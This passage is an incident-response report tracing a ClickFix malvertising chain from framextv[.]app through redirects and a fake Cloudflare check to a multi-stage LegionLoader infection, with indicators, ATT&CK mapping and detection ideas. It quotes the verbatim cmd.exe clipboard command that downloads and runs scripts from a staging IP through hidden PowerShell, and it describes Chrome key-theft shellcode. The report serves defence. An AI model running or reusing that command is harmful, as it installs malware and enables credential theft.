# From Streaming Malvertising to LegionLoader: Anatomy of a 7-Stage ClickFix Intrusion Originating at framextv[.]app

**Publication Case ID:** `CASE-2026-12-19-CLICKFIX-FRAMEXTV`  
**Publication Alignment:** Phase 11.1 — The DFIR Report Structural Model (Original Independent Investigation)  
**Date Published:** 2026-12-19 (UTC / UTC+7)  
**Primary Malware Family:** **LegionLoader** (aliases: **Satacom**, **CurlyGate**)  
**Threat Actor Attribution:** **Unknown** (unattributed financially motivated eCrime operator; no named APT or threat group attribution claimed)  
**Redaction & Evidence Integrity Statement:** All lab identifiers (`DESKTOP-HS743MH`, user `ft`, isolated `hostonly` subnet `192.168.153.x` / FakeNet sinkhole `192.0.2.123`) originate from a controlled FLARE-VM reconstruction. No production victim PII, credentials, or organizational data are present. Every screenshot and command output is genuine and unaltered.

---

## A. Key Takeaways

1. **Malvertising TDS Chains Bypass Headless Sandboxes Before Delivering ClickFix (`EVD-01`–`EVD-03`):** The newly registered streaming portal `framextv[.]app` (registered 2026-12-18) embeds anti-inspection (`disable-devtool`) and Ad-Maven popunder Traffic Distribution System (TDS) scripts (`d7oc8z3lu6svo.cloudfront[.]net/?lzcod=1736074` & `1736075`). Automated headless browsers were filtered out by FingerprintJS; only genuine interactive Windows Chrome traffic triggered the 4-hop redirect chain (`werefilledwit[.]org` -> `tcliktrc[.]online` -> `mangatrafficpro[.]pics` -> `8v1mow.otakumediaconsult[.]bond`) that hijacked the clipboard with a 222-byte obfuscated `cmd.exe` command.
2. **Decimal IPv4 Notation Evades DNS Logging, While PowerShell Event ID 4104 Defeats Multi-Layer Obfuscation (`EVD-05`–`EVD-06`):** The ClickFix clipboard command reconstructs `curl` via batch variable slicing (`set w=cu& set s=rl& call %w%%s%`) and fetches `tak.txt` and `J68.ps1` from decimal IP `1578783670` (`94.26.83[.]182`), generating zero DNS telemetry. However, Windows PowerShell Script Block Logging (Event ID 4104) automatically captured the entire 24,844-byte decoded Stage-2 script (`Oaiajfwnvn`), defeating both 16-word dictionary nibble encoding and `CreateDelegate` reflection.
3. **Six-Stage Packing & VMware Anti-VM Conceal LegionLoader (`EVD-07`–`EVD-10`):** Stage-2 displays a convincing dark-mode WPF decoy (`CloudTrust Auth` / Cloudflare orange `#F38020` progress bar), compiles an ephemeral C# P/Invoke DLL via `csc.exe` -> `cvtres.exe` (recoverable in RAM via Volatility 3 `windows.psscan`), and reflectively loads a chain spanning AES-256-CBC (`trjtr.bba`), x64 PIC XTEA, an 8.32 MB bloated MinGW-w64 Threadpool crypter (`Routine Viewer Pro`), and Stage-5 shellcode that queries `HKLM\...\PCI\VEN_15AD&DEV_0405...\HardwareID` (VMware SVGA II) and exits cleanly (`Exit Status: 0`) when virtualized.
4. **Live Stage-6 Beacon Decrypted Verbatim & Embedded Stage-7 Chrome ABE Bypass Uncovered (`EVD-09`, `EVD-11`, `EVD-12`):** Bypassing Stage-5's VMware check exposed Stage-6 (`stage6_final_malware.exe`, LegionLoader PE64 compiled 2026-12-14) beaconing over HTTPS `POST /nfront.php` to `goldeneggnovato[.]com` (`45.155.69[.]216`) with a hardcoded legacy Vivaldi User-Agent (`Vivaldi/5.3.2679.68`) and Windows WinHTTP JA3 (`a0e9f5d64349fb13191bc781f81f42e1`). Manual disassembly refuted a `capa` `HC-128` false positive (triggered by SHA-256 `0x140038420`), proved C2 encryption uses **RC4 (`0x140037ca0`)** to transmit a JSON host fingerprint (`{"44EFF14D": "Windows 10.0.19045", ...}`), and unpacked an embedded **6,640-byte 48-round Feistel-encrypted Stage-7 shellcode** targeting Chrome App-Bound Encryption COM `IElevator` (`{1BF5208B-295F-4992-B5F4-3A9BB6494838}`) over a named pipe (`D:(A;;GA;;;WD)`).
5. **High-Fidelity Detection Opportunities Span Host, Script, Network, and TLS Layers:** Defenders achieve near-zero false positives by detecting (a) `curl.exe` targeting 9–10 digit decimal IPs into `%TEMP%`, (b) PowerShell EID 4104 containing `CreateDelegate([Func[string, scriptblock]])` or WPF `#F38020` + `VirtualAlloc`/`CreateThread`, (c) `powershell.exe -w h -ep bypass -> csc.exe`, (d) HTTPS `POST /nfront.php` or `/nback.php` with `Vivaldi/5.3.2679.68` (or JA3/UA mismatch between Windows Schannel WinHTTP JA3 and Chromium/Vivaldi UA), and (e) disabling `Win+R` (`Explorer\NoRun = 1`) for standard users.

---

## B. Case Summary

The investigation was initiated following a CrowdStrike Falcon EDR ClickFix alert referencing user access to the movie-streaming website `framextv[.]app`. To verify the full infection chain safely without exposing analyst systems, a hardened VMware Workstation FLARE-VM (`DESKTOP-HS743MH`, Windows 10 Pro x64 Build 19045.2965, user `ft`) was instrumented with Sysmon v15.22, Security 4688 command-line logging, PowerShell Event ID 4104, Process Monitor, Dumpcap (`SSLKEYLOGFILE`), and FakeNet-NG.

During Phase 2 live capture (`2026-12-19 10:33:01–10:33:21 UTC`), visiting `framextv[.]app` in a non-headless interactive Google Chrome session loaded two Ad-Maven popunder scripts from Amazon CloudFront (`d7oc8z3lu6svo.cloudfront[.]net`). Clicking "Watch Now" opened a popunder that traversed four TDS hops (`werefilledwit[.]org` -> `tcliktrc[.]online` -> `mangatrafficpro[.]pics`, which XOR-decrypted its target URL using key `uWv8jXtaPqA5NJDddE38`) before landing on `8v1mow.otakumediaconsult[.]bond/?nIShKtsfcU63S`. That page presented a spoofed Cloudflare Turnstile "Verify you are human" screen (fake Ray ID `v13mjcggvch28y8o`) instructing the victim to click the checkbox, press `Win+R`, press `Ctrl+V`, and press `Enter`. Behind the scenes, JavaScript silently wrote a 222-byte obfuscated `cmd.exe` command to the Windows clipboard.

In Run-1 (`11:09:19–11:09:35 UTC`, strictly `hostonly` isolated with FakeNet-NG serving the safely captured Stage-1 and Stage-3 files), executing the exact clipboard command caused `cmd.exe` to assemble `curl` from environment variables and download `tak.txt` and `J68.ps1` from decimal IP `1578783670` (`94.26.83[.]182`, AS207043, Germany). A `for /f` loop executed `tak.txt`, launching hidden PowerShell (`-w h -nop -ep bypass -File J68.ps1`). `J68.ps1` decoded a 24,844-byte Stage-2 script that displayed a fake dark-mode Cloudflare verification window (`CloudTrust Auth`) while compiling a C# P/Invoke helper (`KF4771`) via `csc.exe` and `cvtres.exe`, downloading `trjtr.bba` (8.33 MB), decrypting it with AES-256-CBC, and executing Stages 3–5 reflectively in memory. Inside memory, Stage-5 checked the VMware SVGA PCI hardware key (`VEN_15AD&DEV_0405`) and exited cleanly (`Exit Status: 0`) without contacting C2.

Through combined static unpacking (AES-256-CBC -> 32-round XTEA -> Win32 breakpoint dump of Stage-4's `jmp rdx` Threadpool trampoline -> CryptoAPI AES-256-CBC + full byte reversal), the final Stage-6 payload (`stage6_final_malware.exe`, 500,736 bytes, compiled `2026-12-14 21:46:41 UTC`) was recovered and identified as **LegionLoader (Satacom / CurlyGate)**. Direct isolated execution of Stage-6 in Run-2 (`11:25:15–11:25:17 UTC`) produced a live DNS query and HTTPS `POST /nfront.php` check-in to `goldeneggnovato[.]com` (passive DNS A record `45.155.69[.]216`, Netherlands). Manual reverse engineering decrypted the live 140-byte beacon via RC4 into exact JSON host telemetry, extracted all 20 encrypted configuration strings (revealing a second URI `nback.php` and masqueraded filenames `Svie24xHm5.png` and `jaw9Bytr4W.png`), and unpacked an embedded 6,640-byte Stage-7 Chrome App-Bound Encryption (ABE) bypass shellcode protected by a custom 48-round Feistel cipher.

**What Remains Unknown (Assessment Limitations):** Because all dynamic testing remained strictly air-gapped behind FakeNet-NG, Stage-6 received a dummy HTML response instead of encrypted RC4 C2 tasking, triggering an unhandled access violation (`0xC0000005` / `WerFault.exe`). Consequently, the exact follow-on secondary payload (e.g., specific info-stealer `.msi`/`.exe` or browser hijacker) that the live C2 server `goldeneggnovato[.]com/nfront.php` would have delivered on a bare-metal internet-connected host was intentionally not retrieved and remains unconfirmed.

---

## C. MITRE ATT&CK Tactical Breakdown

Only validated observations are claimed as confirmed runtime actions. Tactics not observed during isolated lab execution are explicitly marked with assessment limitations; static capabilities discovered solely via reverse engineering are strictly separated from runtime observations.

### 1. Initial Access
- **Confirmed Technique:** `T1189` — Drive-by Compromise (Malvertising TDS leading to ClickFix)
- **Technical Explanation:** `framextv[.]app` (Cloudflare proxied `104.21.43[.]247`, `172.67.190[.]168`; OVH edges `51.79.84[.]18` and `57.129.186[.]224` exposed via CT logs) loads Ad-Maven popunder scripts (`lzcod=1736074`, `1736075`) from `d7oc8z3lu6svo.cloudfront[.]net` alongside `disable-devtool`. User interaction ("Watch Now") launches a 4-hop TDS redirect (`werefilledwit[.]org` -> `tcliktrc[.]online` HTTP 307 -> `mangatrafficpro[.]pics/indexindouble.php` XOR key `uWv8jXtaPqA5NJDddE38` -> `8v1mow.otakumediaconsult[.]bond/?nIShKtsfcU63S`).
- **Process / Network / Artifacts:** `chrome.exe`; `browser/chrome_history.sqlite`; `network/phase2_real_chrome.pcapng` + `phase2_chrome_tls_keys.log`; `browser/index-aDj7TPog.js`; `browser/mangatrafficpro_indexindouble.php`.
- **Relevant Screenshots & Evidence References:** `EVD-01` ([EVD-01_framextv_home_annotated.png](writeups/clickfix-framextv-legionloader/screenshots/EVD-01_framextv_home_annotated.png)), `EVD-02` ([EVD-02_admaven_popunder_click_annotated.png](writeups/clickfix-framextv-legionloader/screenshots/EVD-02_admaven_popunder_click_annotated.png)), `EVD-03` ([EVD-03_clickfix_fake_cloudflare_lure_annotated.png](writeups/clickfix-framextv-legionloader/screenshots/EVD-03_clickfix_fake_cloudflare_lure_annotated.png)).

### 2. Execution
- **Confirmed Techniques:** `T1204.004` (User Execution: Malicious Copy and Paste), `T1059.003` (Windows Command Shell), `T1059.001` (PowerShell)
- **Technical Explanation:** `8v1mow.otakumediaconsult[.]bond` injects a 222-byte obfuscated command into the Windows clipboard and tricks the victim into executing it. `cmd.exe` (PID `4396`) invokes native `curl.exe` (PIDs `6452`, `472`) to drop `tak.txt` and `J68.ps1` into `%TEMP%`, then parses `tak.txt` via `for /f` to spawn hidden `powershell.exe` (PID `644`), which decodes Stage-2 and invokes it via `CreateDelegate([Func[string, scriptblock]])`.
- **Actual Command Lines:**
  - `cmd.exe` (PID `4396`): `"C:\Windows\System32\cmd.exe" /c set "__VS_WIN_64BIT=true"& set s=rl& set w=cu& cd %tmp%&& call %w%%s% -sLo %tmp%\tak.txt 1578783670/58?h2p4ME&& call %w%%s% -sLo %tmp%\J68.ps1 1578783670/59?h2p4ME&& for /f "delim%SystemRoot:~-1,1%=" %i in (tak.txt) do %i`
  - `curl.exe` (PID `6452`): `curl -sLo C:\Users\ft\AppData\Local\Temp\tak.txt 1578783670/58?h2p4ME`
  - `curl.exe` (PID `472`): `curl -sLo C:\Users\ft\AppData\Local\Temp\J68.ps1 1578783670/59?h2p4ME`
  - `powershell.exe` (PID `644`): `powershell.exe -w h -nop -ep bypass -File J68.ps1`
- **Artifacts & Event IDs:** Sysmon EID `1`, `11`; Security EID `4688`; PowerShell Operational EID `4104`; `SYSTEM` hive BAM (`\Device\HarddiskVolume3\Windows\System32\cmd.exe` at `2026-12-19 11:09:35 UTC`).
- **Evidence References:** `EVD-05`, `EVD-06`, `EVD-08`.

### 3. Persistence
- **Observed Status:** **Not Observed Dynamically.**
- **Assessment Limitation & Static Note:** Differential `autorunsc64.exe`, `schtasks /query`, and `HKCU`/`HKLM` `Run`/`RunOnce` registry snapshots across Run-1 and Run-2 confirmed zero persistence entries were created during isolated lab execution (Run-1 aborted at Stage-5 anti-VM; Run-2 crashed on FakeNet dummy HTML). Static `FLOSS` analysis of `stage6_final_malware.exe` identified two `RunOnce` stack strings (potential `T1547.001` capability), which is excluded from the confirmed ATT&CK Navigator layer because it was not observed executing.

### 4. Privilege Escalation
- **Observed Status:** **Not Observed.**
- **Assessment Limitation:** All victim-side processes (`chrome.exe`, `cmd.exe`, `curl.exe`, `powershell.exe`, `csc.exe`, `stage6_final_malware.exe`) executed strictly under standard medium-integrity user context (`DESKTOP-HS743MH\ft`, SID `S-1-5-21-1173231527-3445081388-160165224-1000`). No UAC bypass, token manipulation, or service-escalation artifacts were observed.

### 5. Defense Evasion
- **Confirmed Techniques:** `T1027.010` (Command Obfuscation), `T1027.004` (Compile After Delivery), `T1027.001` (Binary Padding), `T1027.002` (Software Packing), `T1140` (Deobfuscate/Decode), `T1620` (Reflective Code Loading), `T1564.003` (Hidden Window), `T1497.001` (Virtualization/Sandbox Evasion: System Checks), `T1036.005` (Masquerading).
- **Technical Explanation & Observed Evidence:**
  - *Command & Script Obfuscation (`T1027.010`):* Variable slicing (`%w%%s%`, `%SystemRoot:~-1,1%`), decimal IP (`1578783670`), 16-word dictionary nibble encoding (`J68.ps1`), negative integer char arrays (`stage2_decoded.ps1`).
  - *Hidden Window + Masquerading (`T1564.003`, `T1036.005`):* `-w h` + P/Invoke `ShowWindow(0)` hides PowerShell while WPF renders `CloudTrust Auth` ("Cloudflare — Verifying you are human", `#F38020`, `EVD-04`). Stage-4 PE VersionInfo spoofs `Routine Viewer Pro` (`Schemafresh Logic`).
  - *Compile After Delivery (`T1027.004`):* `powershell.exe` (PID `644`) drops `%TEMP%\0vuvzfdl.cmdline` and spawns `csc.exe` (PID `996`) -> `cvtres.exe` (PID `6480`) to compile C# P/Invoke class `KF4771` (`VirtualAlloc`, `VirtualProtect`, `CreateThread`) into `%TEMP%\0vuvzfdl.dll` (Sysmon EID `1`/`11` + Volatility 3 `windows.psscan` `EVD-08`).
  - *Multi-Layer Packing, Bloating & Reflective Loading (`T1027.001`, `T1027.002`, `T1140`, `T1620`):* Stage-2 AES-256-CBC -> Stage-3 PIC CRC32 (`0xEDB88320`) + 32-round XTEA -> Stage-4 7.7 MB bloated `.text` + 37-state dispatcher + `CreateThreadpoolWork` `jmp rdx` (`0x14004cb70`) -> Stage-5 CryptoAPI `CALG_AES_256` (`0x6610`) + full byte reversal (`EVD-10`).
  - *Anti-VM Evasion (`T1497.001`):* Stage-5 routine `0x8961f` queried `HKLM\System\CurrentControlSet\Enum\PCI\VEN_15AD&DEV_0405&SUBSYS_040515AD&REV_00\3&61aaa01&0&78\HardwareID` at `11:09:33.310 UTC` (`run1_procmon.csv`, `EVD-07`) and exited cleanly (`Exit Status: 0`) at `11:09:35.661 UTC`.
- **Static-Only Capabilities (Excluded from Confirmed Layer):** Stage-6 `FLOSS` stack strings contain AMSI patching indicators (`\System32\Amsi.dll`, `AmsiScanBuffer`, `AmsiScanString`, `LdrLoadDll` — potential `T1562.001`), hollowing targets (`RuntimeBroker.exe`, `explorer.exe`, `ilasm.exe`, `csc.exe` + `Wow64SetThreadContext`/`QueueUserAPC` — potential `T1055.012`), and `msiexec.exe /i` (potential `T1218.007`). None executed dynamically during isolated containment.
- **Relevant Screenshot:** `EVD-04` ([EVD-04_run1_cloudtrust_wpf_decoy_annotated.png](writeups/clickfix-framextv-legionloader/screenshots/EVD-04_run1_cloudtrust_wpf_decoy_annotated.png)).

### 6. Credential Access
- **Observed Status:** **Not Observed Dynamically.**
- **Assessment Limitation & Verified Static Capability:** No live credential extraction occurred during Run-1 or Run-2 containment (Stage-6 did load `DPAPI.DLL` prior to crashing). However, manual reverse engineering decrypted an embedded **6,640-byte Stage-7 PIC x64 shellcode** (`0x140073c40`, 48-round Feistel cipher `0x140038300`, SHA-256 `c318d3e2460fe620db1b618a50067336ec5af3657f3e15fe6b07654cfaed236d`, `EVD-12`) specifically engineered to inject into `\Google\Chrome\Application\chrome.exe`, read `"app_bound_encrypted_key"` (`APPB`) from `Local State`, invoke Chrome COM `IElevator` (`{1BF5208B-295F-4992-B5F4-3A9BB6494838}`), and exfiltrate the decrypted Chrome v20 master key via `\\.\pipe\<GUID>` (SDDL `D:(A;;GA;;;WD)` — potential `T1555.003`). Because execution did not occur in lab, `T1555.003` is excluded from the confirmed ATT&CK Navigator layer.

### 7. Discovery
- **Confirmed Technique:** `T1082` — System Information Discovery
- **Technical Explanation:** Decryption of the live captured Stage-6 C2 beacon (`EVD-11`) proved Stage-6 actively collected the exact host operating system build (`"44EFF14D": "Windows 10.0.19045"`) and a 32-bit host fingerprint (`"34585126": 3639706137`) prior to transmitting the check-in. Stage-5 also performed PCI hardware enumeration (`T1497.001`).
- **Static-Only Capabilities:** `capa` identified imports for `EnumSystemFirmwareTables`, `GlobalMemoryStatusEx`, and `GetSystemDefaultUILanguage` (potential `T1614.001`).

### 8. Lateral Movement
- **Observed Status:** **Not Observed.**
- **Assessment Limitation:** Investigation occurred in a single-host `hostonly` isolated FLARE-VM without Active Directory domain membership or peer hosts. No SMB/RDP/WinRM/WMI lateral movement attempts were recorded in `run1_dynamic.pcapng`, `s6_dynamic.pcapng`, or Sysmon.

### 9. Collection
- **Observed Status:** **Not Observed Dynamically.**
- **Assessment Limitation:** No archive staging, clipboard exfiltration, or browser database reads occurred during contained execution (Stage-7 Chrome ABE extraction was not triggered prior to Stage-6 crash).

### 10. Command and Control
- **Confirmed Techniques:** `T1105` (Ingress Tool Transfer), `T1071.001` (Application Layer Protocol: Web Protocols), `T1573.001` (Encrypted Channel: Symmetric Cryptography)
- **Technical Explanation:**
  - *Staging (`T1105`):* `curl.exe` fetched `tak.txt` and `J68.ps1` and `powershell.exe` (PID `644`, Sysmon EID `3`) connected directly to `94.26.83[.]182:80` to fetch `/yrjrs/trjtr.bba` (`EVD-07`).
  - *Stage-6 Live C2 Beacon (`T1071.001`, `T1573.001`):* `stage6_final_malware.exe` (PID `5056`) issued DNS query `goldeneggnovato[.]com` (Sysmon EID `22`; real passive A record `45.155.69[.]216`), initiated TLS 1.2 ClientHello (`s6_dynamic.pcapng`, `11:25:15.805 UTC`, WinHTTP JA3 `a0e9f5d64349fb13191bc781f81f42e1`), and transmitted `POST /nfront.php` (`Host: goldeneggnovato.com`, `User-Agent: ... Chrome/114.0.0.0 Safari/537.36 Vivaldi/5.3.2679.68`, `Content-Length: 188`, `EVD-09`). RC4 decryption (`0x140037ca0`, 31-byte key `10dda87d124c6c60368b7b814dad0279c3c7f03e86d58df8d9458523b24ea1` at `0x140076490`) recovered the verbatim 140-byte JSON check-in (`EVD-11`).

### 11. Exfiltration
- **Observed Status:** **Not Observed Dynamically.**
- **Assessment Limitation:** Static decryption of Stage-6 String Table `0x140076c50` revealed a secondary URI `nback.php` (`https://%s/%s?a=%s`) typically used by LegionLoader for follow-on status/exfiltration callbacks, but no outbound data exfiltration occurred under FakeNet-NG containment.

### 12. Impact
- **Observed Status:** **Not Observed.**
- **Assessment Limitation:** No file encryption, shadow copy deletion, service disruption, or destructive host modification occurred.

---

## D. Timeline Visualization

### Timezone Normalization Note
Windows Event Logs (`Sysmon_Operational.evtx`, `Security.evtx`, `PowerShell_Operational.evtx`), PCAP captures, Chrome History conversions, `SYSTEM` hive BAM FILETIMEs, and Volatility 3 outputs natively record **UTC**. Process Monitor (`run1_procmon.csv`) and FakeNet-NG filenames (`http_post_20261219_182516.txt`) record guest local time (**`UTC+7`**, verified directly from `SYSTEM\ControlSet001\Control\TimeZoneInformation`: `TimeZoneKeyName = N. Central Asia Standard Time`, `ActiveTimeBias = -420 minutes`). Both original and normalized (`UTC+7`) timestamps are preserved below and in the machine-readable CSV: [detailed_forensic_timeline.csv](writeups/clickfix-framextv-legionloader/detailed_forensic_timeline.csv).

### High-Level Attack Timeline Graphic
![High-Level Attack Timeline Graphic](writeups/clickfix-framextv-legionloader/visuals/attack_timeline_graphic.png)

### Detailed Forensic Timeline Table (Original & Normalized UTC+7)

| Original Timestamp | Normalized (UTC+7) | Host | User | Process | Event Description | Evidence Source | Confidence |
| :--- | :--- | :--- | :--- | :--- | :--- | :--- | :--- |
| `2026-12-14 21:46:41 UTC` | `2026-12-15 04:46:41 UTC+7` | N/A | Unknown | MSVC Linker | Stage-6 LegionLoader PE64 compiled (`TimeDateStamp`) | PE Header (`stage6_final_malware.exe`) | High |
| `2026-12-18 08:20:33 UTC` | `2026-12-18 15:20:33 UTC+7` | N/A | Unknown | N/A | `framextv[.]app` registered via Hostinger | RDAP / Passive Intel | High |
| `2026-12-19 04:59:38 UTC` | `2026-12-19 11:59:38 UTC+7` | N/A | Unknown | N/A | Mirror `framextv[.]xyz` observed redirecting to `framextv[.]app` | urlscan.io (TI) | Medium |
| `2026-12-19 10:33:01.232 UTC` | `2026-12-19 17:33:01.232 UTC+7` | `DESKTOP-HS743MH` | `ft` | `chrome.exe` | TLS ClientHello SNI `framextv[.]app` (`104.21.43.247`); Ad-Maven loads | Phase-2 PCAP + SSLKEYLOG | High |
| `2026-12-19 10:33:02 UTC` | `2026-12-19 17:33:02 UTC+7` | `DESKTOP-HS743MH` | `ft` | `chrome.exe` | Chrome records navigation to `https://framextv[.]app/` (`EVD-01`) | Chrome `History` SQLite | High |
| `2026-12-19 10:33:17 UTC` | `2026-12-19 17:33:17 UTC+7` | `DESKTOP-HS743MH` | `ft` | `chrome.exe` | Click on Watch Now opens Ad-Maven popunder `werefilledwit[.]org` (`EVD-02`) | Chrome `History` + PCAP | High |
| `2026-12-19 10:33:20 UTC` | `2026-12-19 17:33:20 UTC+7` | `DESKTOP-HS743MH` | `ft` | `chrome.exe` | Redirects via `tcliktrc[.]online` (307) -> `mangatrafficpro[.]pics` (XOR) | Chrome `History` + PCAP | High |
| `2026-12-19 10:33:21 UTC` | `2026-12-19 17:33:21 UTC+7` | `DESKTOP-HS743MH` | `ft` | `chrome.exe` | Fake Cloudflare lure `8v1mow.otakumediaconsult[.]bond`; 222-B clipboard hijack (`EVD-03`) | Chrome `History` + Clipboard | High |
| `2026-12-19 11:09:19.226 UTC` | `2026-12-19 18:09:19.226 UTC+7` | `DESKTOP-HS743MH` | `ft` | `cmd.exe` (4396) | Run-1 executes ClickFix CMD command (`1578783670` = `94.26.83[.]182`) | Sysmon EID 1 / Sec 4688 | High |
| `2026-12-19 11:09:19.360 UTC` | `2026-12-19 18:09:19.360 UTC+7` | `DESKTOP-HS743MH` | `ft` | `curl.exe` (6452, 472) | Downloads `tak.txt` and `J68.ps1` (592 KB) into `%TEMP%` | Sysmon EID 1 / EID 11 | High |
| `2026-12-19 11:09:19.852 UTC` | `2026-12-19 18:09:19.852 UTC+7` | `DESKTOP-HS743MH` | `ft` | `powershell.exe` (644) | `for /f` executes `powershell.exe -w h -nop -ep bypass -File J68.ps1` | Sysmon EID 1 / Sec 4688 | High |
| `2026-12-19 11:09:21.690 UTC` | `2026-12-19 18:09:21.690 UTC+7` | `DESKTOP-HS743MH` | `ft` | `powershell.exe` (644) | PS EID 4104 logs full decoded 24,844 B Stage-2 (`Oaiajfwnvn`) | PowerShell EID 4104 | High |
| `2026-12-19 11:09:22.632 UTC` | `2026-12-19 18:09:22.632 UTC+7` | `DESKTOP-HS743MH` | `ft` | `powershell.exe` (644) | Displays WPF decoy `CloudTrust Auth` (`EVD-04`) | PowerShell EID 4104 + Screen | High |
| `2026-12-19 11:09:26.225 UTC` | `2026-12-19 18:09:26.225 UTC+7` | `DESKTOP-HS743MH` | `ft` | `csc.exe` (996) -> `cvtres.exe` (6480) | `Add-Type` compiles `KF4771` into `%TEMP%\0vuvzfdl.dll` (recovered in RAM) | Sysmon EID 1/11 + Vol3 `psscan` | High |
| `2026-12-19 11:09:27.822 UTC` | `2026-12-19 18:09:27.822 UTC+7` | `DESKTOP-HS743MH` | `ft` | `powershell.exe` (644) | HTTP GET `http://94.26.83[.]182/yrjrs/trjtr.bba` (Stages 3–5 in memory) | Sysmon EID 3 + FakeNet-NG | High |
| `2026-12-19 18:09:33.310 UTC+7` | `2026-12-19 18:09:33.310 UTC+7` | `DESKTOP-HS743MH` | `ft` | `powershell.exe` (644) | Queries `HKLM\...\PCI\VEN_15AD&DEV_0405...\HardwareID` (VMware SVGA) | `run1_procmon.csv` (Local) | High |
| `2026-12-19 18:09:35.661 UTC+7` | `2026-12-19 18:09:35.661 UTC+7` | `DESKTOP-HS743MH` | `ft` | `powershell.exe` (644) / `cmd.exe` | Clean `Exit Status: 0`; `SYSTEM` BAM records `cmd.exe` at `11:09:35 UTC` | ProcMon + `SYSTEM` Hive BAM | High |
| `2026-12-19 11:25:15.645 UTC` | `2026-12-19 18:25:15.645 UTC+7` | `DESKTOP-HS743MH` | `ft` | `stage6_final_malware.exe` (5056) | Run-2 isolated launch of unpacked Stage-6 LegionLoader PE64 | Sysmon EID 1 (Run-2) | High |
| `2026-12-19 11:25:15.805 UTC` | `2026-12-19 18:25:15.805 UTC+7` | `DESKTOP-HS743MH` | `ft` | `stage6_final_malware.exe` (5056) | TLS 1.2 ClientHello SNI `goldeneggnovato[.]com` (WinHTTP JA3 `a0e9f5d64349fb13191bc781f81f42e1`) | `s6_dynamic.pcapng` | High |
| `2026-12-19 18:25:16 UTC+7` | `2026-12-19 18:25:16 UTC+7` | `DESKTOP-HS743MH` | `ft` | `stage6_final_malware.exe` (5056) | HTTPS `POST /nfront.php` (188-B Base64 RC4 JSON, Vivaldi 5.3 UA) | FakeNet-NG (`EVD-09`) | High |
| `2026-12-19 11:25:16.122 UTC` | `2026-12-19 18:25:16.122 UTC+7` | `DESKTOP-HS743MH` | `ft` | `WerFault.exe` (4240, 6424) | Access violation (`0xC0000005`) parsing FakeNet dummy HTML | Sysmon EID 1 (Run-2) | High |
| `2026-12-19 11:25:17.776 UTC` | `2026-12-19 18:25:17.776 UTC+7` | `DESKTOP-HS743MH` | `ft` | `stage6_final_malware.exe` (5056) | DNS A query `goldeneggnovato[.]com` (`::ffff:192.0.2.123`; real IP `45.155.69[.]216`) | Sysmon EID 22 (Run-2) | High |

---

## E. Diamond Model of Intrusion Analysis

![Diamond Model of Intrusion Analysis](writeups/clickfix-framextv-legionloader/visuals/diamond_model_graphic.png)

| Diamond Component | Details | Relationship Classification |
| :--- | :--- | :--- |
| **Adversary** | **Unknown Adversary.** Financially motivated eCrime operator/affiliate. Consistent with the evidentiary discipline of The DFIR Report, this intrusion is **not attributed** to any named APT or ransomware group solely on shared LegionLoader tooling or malvertising infrastructure. | Intelligence-Based Association (Dashed Edges to Capability & Infrastructure) |
| **Capability** | Ad-Maven popunder + FingerprintJS evasion; JS XOR TDS (`uWv8jXtaPqA5NJDddE38`); fake Cloudflare ClickFix clipboard hijacker; 6-stage loader (`cmd` decimal IP `curl` -> 16-word nibble PS -> WPF `CloudTrust Auth` + `Add-Type` + AES-256-CBC -> PIC XTEA -> MinGW Threadpool crypter -> VMware SVGA Anti-VM + CryptoAPI AES-256 + byte-reversal); **LegionLoader (Satacom / CurlyGate)** using RC4 C2 and 48-round Feistel Stage-7 Chrome ABE COM `IElevator` bypass shellcode. | **Directly Observed** (Solid Edges to Infrastructure & Victim) |
| **Infrastructure** | **Entry:** `framextv[.]app` (Cloudflare `104.21.43[.]247`, `172.67.190[.]168`; passive CT OVH edges `51.79.84[.]18`, `57.129.186[.]224`; passive mirror `framextv[.]xyz`). **TDS:** `d7oc8z3lu6svo.cloudfront[.]net`, `werefilledwit[.]org`, `tcliktrc[.]online`, `mangatrafficpro[.]pics`. **Lure:** `8v1mow.otakumediaconsult[.]bond`, `d3gzvoml0v92ql.cloudfront[.]net`. **Staging:** `94.26.83[.]182` (AS207043, DE). **C2:** `goldeneggnovato[.]com` (passive A record `45.155.69[.]216`, NL). | **Directly Observed** (Lab Traffic) + **Intelligence-Based** (OVH CT edges, `framextv[.]xyz`, `45.155.69[.]216`) |
| **Victim** | Endpoint `DESKTOP-HS743MH`, Windows 10 Pro 64-bit Build 19045.2965 (`UTC+7`), medium-integrity user `ft` (`S-1-5-21-1173231527-3445081388-160165224-1000`), Google Chrome (Win64). | **Directly Observed** |

---

## F. Forensic Evidence Presentation

All four screenshots below are genuine, unaltered lab captures with standardized top evidence identification banners added to separate copies (`*_annotated.png`; untouched originals preserved alongside as `*_original.png`). No production CrowdStrike Falcon UI screenshot is included because lab reconstruction used Sysmon, Security 4688, PowerShell 4104, ProcMon, PCAP, and Volatility 3.

### Visual Evidence (`EVD-01` – `EVD-04`)

#### `EVD-01` — Entry Website Loaded (`framextv[.]app`)
![EVD-01 framextv.app Home Loaded](writeups/clickfix-framextv-legionloader/screenshots/EVD-01_framextv_home_annotated.png)
- **Original Source:** Interactive Chrome desktop capture inside FLARE-VM (`01_home_loaded.png`).
- **Timestamps:** `2026-12-19 10:33:02 UTC` (`17:33:02 UTC+7`).
- **Highlighted Fields:** Browser address bar (`framextv.app`), "Watch Now" call-to-action button, rendered streaming UI hiding background Ad-Maven TDS scripts (`lzcod=1736074`/`1736075`).
- **What It Proves:** `framextv[.]app` actively renders as a consumer movie-streaming portal to interactive Windows Chrome users (bypassing `disable-devtool` when DevTools are closed).
- **What It Does NOT Prove:** By itself, this screenshot does not prove malvertising redirection or payload delivery; those are proven by `EVD-02`, `EVD-03`, and decrypted PCAP traffic.

#### `EVD-02` — Post-Click Ad-Maven Popunder Trigger
![EVD-02 Post-Click Ad-Maven Popunder](writeups/clickfix-framextv-legionloader/screenshots/EVD-02_admaven_popunder_click_annotated.png)
- **Original Source:** Interactive Chrome capture immediately after clicking "Watch Now" (`02_after_click1_watchnow.png`).
- **Timestamps:** `2026-12-19 10:33:17 UTC` (`17:33:17 UTC+7`).
- **Highlighted Fields:** Navigation state transition corresponding to Chrome History `werefilledwit[.]org` -> `tcliktrc[.]online` -> `mangatrafficpro[.]pics`.
- **What It Proves:** Normal user interaction on `framextv[.]app` triggers immediate malvertising redirection without requiring any download click.
- **What It Does NOT Prove:** Does not reveal the intermediate HTTP 307 or JS XOR redirector key (`uWv8jXtaPqA5NJDddE38`), which are proven via decrypted PCAP (`phase2_real_chrome.pcapng`).

#### `EVD-03` — Fake Cloudflare Turnstile ClickFix Lure (`8v1mow.otakumediaconsult[.]bond`)
